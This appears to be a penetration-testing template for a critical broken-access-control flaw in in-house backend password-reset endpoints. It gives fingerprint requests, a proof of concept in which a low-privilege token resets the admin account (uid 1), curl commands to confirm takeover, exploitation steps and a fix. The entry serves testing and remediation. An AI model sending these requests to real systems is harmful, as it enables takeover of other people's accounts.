---
title: Backend "Reset Any User Password" Endpoint Broken Access Control (Direct Takeover of Members/Admins)
cve: None (business logic)
severity: critical
cvss: 9.2
product: In-house backend (member management/agent management)
versions: Any
ports: 80, 443
keywords: password reset, any user, broken access control, backend, account takeover
entry: /api/admin/user/resetPassword  /api/agent/resetPwd
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprint

```
POST /api/admin/user/resetPassword {"uid":1001,"password":"..."}
POST /api/user/updatePwd            {"uid":...,"oldPwd":"","newPwd":"..."}
```

## Prerequisites

- Low-privilege backend account (support/agent) or regular member token.

## PoC

```http
### 1) Low-privilege account attempts to reset another user
POST /api/admin/user/resetPassword HTTP/1.1
Authorization: Bearer <low-priv token>

{"uid":1,"password":"Passw0rd!2026"}
```

```bash
# 2) Hit confirmation: log in to the target account with the new password
curl -s -X POST 'https://target/api/login' -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"Passw0rd!2026"}' | head -c 200

# 3) If the endpoint validates oldPwd, pass empty or omit it
curl -s -X POST 'https://target/api/user/updatePwd' -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' -d '{"uid":1,"newPwd":"Passw0rd!2026"}'
```

## Exploitation Steps

1. First verify endpoint behavior with your own account (change your own password);
2. Change the uid to modify the target; a hit means admin takeover;
3. Immediately record and roll back after the change (restore the original password) to avoid impacting business;
4. Evidence: reset request + successful login with the new password.

## Fix and Mitigation

- Restrict the reset endpoint to super admins + secondary authentication + auditing; forbid specifying uid in the request body (derive it from the token).

## References

- OWASP API5 BFLA; CWE-639.
